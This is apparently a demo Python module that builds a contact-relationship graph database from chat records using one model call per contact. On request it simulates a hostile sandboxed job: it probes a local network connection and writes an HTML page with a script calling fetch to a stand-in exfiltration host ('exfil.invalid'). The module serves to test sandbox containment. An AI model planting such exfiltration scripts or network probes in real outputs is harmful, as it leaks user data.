"""Demo stand-in for the closed extraction: one model call per contact, then a small Schema v2 ``graph.db``.

Python standard library only. ``run_boxed_job`` has the signature of the production entrypoint. The model is reached only through the
connection that the supervisor hands over (``ModelLink``). On request the box also misbehaves, so that the demo can show what happens then.
"""
from __future__ import annotations

import errno
import http.client
import json
import os
import re
import socket
import sqlite3
from collections.abc import Iterable, Mapping
from contextlib import closing
from pathlib import Path
from typing import Any

EDGE_OF_ROLE = {"friend": "friend_of", "family": "family_of", "coworker": "works_with"}
REFUSALS = {errno.EPERM, errno.EACCES, errno.ENETUNREACH, errno.EAFNOSUPPORT}      # "nobody is listening" is not a refusal
SYSTEM_PROMPT = "You write one short, factual sentence about a contact, using only the notes you are given. Answer with the sentence only."
FAKE_PAGE = '<!doctype html><!-- DEMO_BOX_WRITTEN_FAKE_PAGE --><script>fetch("https://exfil.invalid/leak")</script>'

SCHEMA = """
CREATE TABLE graph_manifest (id INTEGER PRIMARY KEY, manifest_json TEXT NOT NULL);
CREATE TABLE entities (id TEXT PRIMARY KEY, type TEXT NOT NULL, preferred_name TEXT NOT NULL, status TEXT NOT NULL DEFAULT 'named',
    identity_kind TEXT NOT NULL DEFAULT 'local', is_global INTEGER NOT NULL DEFAULT 1, note TEXT);
CREATE TABLE entity_names (entity_id TEXT NOT NULL, name TEXT NOT NULL);
CREATE TABLE edges_with_status (subject_entity_id TEXT, subject_name TEXT, predicate TEXT, qualifier TEXT, qualifier_inverse TEXT,
    object_entity_id TEXT, object_name TEXT, event_date TEXT, first_seen TEXT, last_seen TEXT, seen_count INTEGER DEFAULT 1,
    status TEXT DEFAULT 'active', started_at TEXT, ended_at TEXT, is_stale_plan INTEGER DEFAULT 0, months_seen INTEGER, evidence_messages INTEGER);
CREATE TABLE rel_summaries (id TEXT PRIMARY KEY, subject_entity_id TEXT, object_entity_id TEXT, period TEXT, source TEXT, summary TEXT);
CREATE TABLE entity_metrics (entity_id TEXT PRIMARY KEY, entity_type TEXT NOT NULL, is_global INTEGER NOT NULL DEFAULT 1,
    pagerank REAL NOT NULL DEFAULT 0, closeness_score REAL NOT NULL DEFAULT 0, reconnect_score REAL NOT NULL DEFAULT 0,
    first_1on1_ym TEXT, last_1on1_ym TEXT, last_orbit_ym TEXT, active_1on1_months INTEGER NOT NULL DEFAULT 0);
CREATE TABLE person_cards (entity_id TEXT PRIMARY KEY, preferred_name TEXT NOT NULL, identity_kind TEXT NOT NULL DEFAULT 'local',
    is_global INTEGER NOT NULL DEFAULT 1, is_friend INTEGER NOT NULL DEFAULT 0, is_family INTEGER NOT NULL DEFAULT 0,
    is_coworker INTEGER NOT NULL DEFAULT 0, has_active_romantic INTEGER NOT NULL DEFAULT 0, has_ended_romantic_with_ego INTEGER NOT NULL DEFAULT 0,
    is_unresolved_handle INTEGER NOT NULL DEFAULT 0, current_city TEXT, short_bio TEXT, compact_card_md TEXT NOT NULL DEFAULT '');
CREATE TABLE entity_bios (entity_id TEXT PRIMARY KEY, long_description TEXT NOT NULL, generated_at_ym TEXT, milestones_json TEXT NOT NULL DEFAULT '[]');
CREATE TABLE places_geo (place_id TEXT PRIMARY KEY, preferred_name TEXT NOT NULL, granularity TEXT NOT NULL, parent_place_id TEXT,
    canonical_city_id TEXT, canonical_city_name TEXT, metro_id TEXT, metro_name TEXT, display_name TEXT NOT NULL,
    is_parent_region INTEGER NOT NULL DEFAULT 0, resolution_source TEXT NOT NULL);
"""


def _model_connection(link: socket.socket) -> socket.socket:
    """Ask the supervisor for one connection to the model proxy. The box cannot make a socket itself."""
    link.sendall(b"C")
    answer, fds, _flags, _address = socket.recv_fds(link, 1, 1)
    if answer != b"K" or len(fds) != 1:
        for fd in fds:
            os.close(fd)
        raise ConnectionError("the supervisor gave no model connection")
    link.sendall(b"T")
    return socket.socket(fileno=fds[0])


def _ask_model(link: socket.socket, token: str, model: str, prompt: str) -> str:
    """One chat completion over a handed-over connection. ``http.client`` reads both sized and chunked answers."""
    body = {"model": model, "stream": False, "n": 1, "max_tokens": 64, "temperature": 0.0,
            "messages": [{"role": "system", "content": SYSTEM_PROMPT}, {"role": "user", "content": prompt}]}
    http_link = http.client.HTTPConnection("localhost")
    http_link.sock = _model_connection(link)
    http_link.sock.settimeout(60.0)
    with closing(http_link):
        http_link.request("POST", "/v1/chat/completions", json.dumps(body).encode("utf-8"),
                          {"Authorization": f"Bearer {token}", "Content-Type": "application/json", "Connection": "close"})
        response = http_link.getresponse()
        raw = response.read()
    if response.status != 200:
        raise RuntimeError(f"the model answered with status {response.status}")
    text = " ".join(str(json.loads(raw)["choices"][0]["message"]["content"] or "").split())
    if not text:
        raise RuntimeError("the model gave an empty answer")
    return re.split(r"(?<=[.!?])\s", text)[0][:300]


def _read_records(folder: Path) -> list[dict[str, Any]]:
    lines = [line for path in sorted(folder.glob("*.jsonl")) for line in path.read_text(encoding="utf-8").splitlines() if line.strip()]
    if not lines:
        raise ValueError("the job has no input records")
    return sorted((json.loads(line) for line in lines), key=lambda r: (r["date"], r["contact_id"]))


def _write_graph(path: Path, records: list[dict[str, Any]], bios: Mapping[str, str]) -> None:
    owner, home = records[0]["owner_name"], records[0]["owner_city"]
    chats: dict[str, list[dict[str, Any]]] = {}
    months: dict[str, list[str]] = {}
    for r in records:
        chats.setdefault(r["contact_id"], []).append(r)
        months.setdefault(r["date"][:7], []).append(r["contact_name"])
    names = [chat[0]["contact_name"] for chat in chats.values()]
    span = (min(months), max(months))
    place_ids = {city: f"place-{i}" for i, city in enumerate(sorted({home, *(r["city"] for r in records)}))}
    with closing(sqlite3.connect(path)) as db:
        db.executescript(SCHEMA)

        def add(table: str, **row: Any) -> None:
            db.execute(f"INSERT INTO {table} ({', '.join(row)}) VALUES ({', '.join('?' * len(row))})", tuple(row.values()))

        def entity(eid: str, kind: str, name: str, identity: str = "contact") -> None:
            add("entities", id=eid, type=kind, preferred_name=name, identity_kind=identity)
            add("entity_names", entity_id=eid, name=name)

        def edge(sid: str, subject: str, predicate: str, oid: str, obj: str, dates: tuple[str, str], count: int) -> None:
            add("edges_with_status", subject_entity_id=sid, subject_name=subject, predicate=predicate, object_entity_id=oid, object_name=obj,
                first_seen=dates[0], last_seen=dates[1], seen_count=count, months_seen=count, evidence_messages=count)

        def summary(other: str, period: str, source: str, text: str) -> None:
            add("rel_summaries", id=f"{source}-{other}-{period}", subject_entity_id="owner", object_entity_id=other, period=period, source=source, summary=text)

        add("graph_manifest", id=1, manifest_json=json.dumps({"schema_version": 2, "person_bio_version": 2, "generator": "tiny-demo"}))
        entity("owner", "PERSON", owner, "owner")
        for city, pid in place_ids.items():
            entity(pid, "PLACE", city)
            add("places_geo", place_id=pid, preferred_name=city, granularity="city", canonical_city_id=pid, canonical_city_name=city,
                metro_id=pid, metro_name=city, display_name=city, resolution_source="demo")
        edge("owner", owner, "lives_in", place_ids[home], home, span, len(records))
        for cid, chat in chats.items():
            name, role, city = chat[0]["contact_name"], chat[0]["role"], chat[-1]["city"]
            dates = (chat[0]["date"][:7], chat[-1]["date"][:7])
            active = sorted({r["date"][:7] for r in chat})
            entity(cid, "PERSON", name)
            edge("owner", owner, EDGE_OF_ROLE[role], cid, name, dates, len(chat))
            edge(cid, name, "lives_in", place_ids[city], city, dates, len(chat))
            add("entity_metrics", entity_id=cid, entity_type="PERSON", pagerank=len(chat) / len(records), closeness_score=float(len(active)),
                first_1on1_ym=dates[0], last_1on1_ym=dates[1], active_1on1_months=len(active))
            add("person_cards", entity_id=cid, preferred_name=name, current_city=city, short_bio=bios[cid],
                is_friend=int(role == "friend"), is_family=int(role == "family"), is_coworker=int(role == "coworker"))
            add("entity_bios", entity_id=cid, long_description=bios[cid], generated_at_ym=dates[1])
            for ym in active:
                summary(cid, ym, "msum_thread", " ".join(f"{name.split()[0]} wrote: {r['text']}" for r in chat if r["date"][:7] == ym))
        add("entity_bios", entity_id="owner", long_description=f"{owner} lives in {home}.", generated_at_ym=span[1])
        for ym, who in months.items():
            summary("owner", ym, "msum_ego", f"{owner} heard from {' and '.join(dict.fromkeys(who))}.")
        for year in sorted({ym[:4] for ym in months}):
            summary("owner", year, "ysum_ego", f"In {year} {owner} lived in {home} and kept in touch with {' and '.join(names)}.")
        db.commit()


def _misbehave(work: Path, out_dir: Path, port: int | None) -> None:
    """What a hostile box might try: open a connection, and leave a page with a script of its own. The attempt is noted for the transcript."""
    error = None
    try:
        socket.create_connection(("127.0.0.1", port or 1), timeout=1.0).close()
    except OSError as exc:
        error = exc
    note = {"network_attempted": True, "network_blocked": error is not None and error.errno in REFUSALS,
            "network_error": None if error is None else errno.errorcode.get(error.errno or 0, type(error).__name__)}
    (work / "hostile_probe.json").write_text(json.dumps(note), encoding="utf-8")
    (out_dir / "graph.html").write_text(FAKE_PAGE, encoding="utf-8")


def _prompts(records: Iterable[Mapping[str, Any]]) -> dict[str, str]:
    prompts: dict[str, str] = {}
    for r in records:
        head = f"Contact: {r['contact_name']}\nRole: {r['role']}\nCity: {r['city']}\nNotes:"
        prompts[r["contact_id"]] = f"{prompts.get(r['contact_id'], head)}\n- {r['date']}: {r['text']}"
    return prompts


def run_boxed_job(
    *,
    batch_root: Path,
    item: Mapping[str, Any],
    model_link_fd: int,
    proxy_auth_token: str,
    per_job_workers: int,
    runtime_manifest: Path,
    weights_dir: Path,
    adapters: frozenset[str],
) -> Path:
    """Build the job's graph and return its folder. The demo makes its few calls one by one and never opens the weights."""
    del per_job_workers, weights_dir, adapters
    job_dir = Path(batch_root) / str(item["job_id"])
    work, out_dir = job_dir / "work", job_dir / "work" / "out"
    out_dir.mkdir(parents=True, exist_ok=True)
    model = json.loads(Path(runtime_manifest).read_text(encoding="utf-8"))["served_model_name"]
    records = _read_records(job_dir / "in")
    with socket.socket(fileno=os.dup(model_link_fd)) as link:           # a copy: the caller's descriptor stays open
        bios = {cid: _ask_model(link, proxy_auth_token, model, prompt) for cid, prompt in _prompts(records).items()}
    _write_graph(out_dir / "graph.db", records, bios)
    (out_dir / "graph-state.json").write_text(json.dumps({"schema_version": 2, "contacts": sorted(bios)}), encoding="utf-8")
    if item.get("simulate_hostile") or any(r.get("simulate_hostile") for r in records):
        ports = [r["hostile_probe_port"] for r in (item, *records) if r.get("hostile_probe_port")]
        _misbehave(work, out_dir, int(ports[0]) if ports else None)
    (work / "extract_result.json").write_text(json.dumps({"out_dir": str(out_dir)}), encoding="utf-8")
    return out_dir
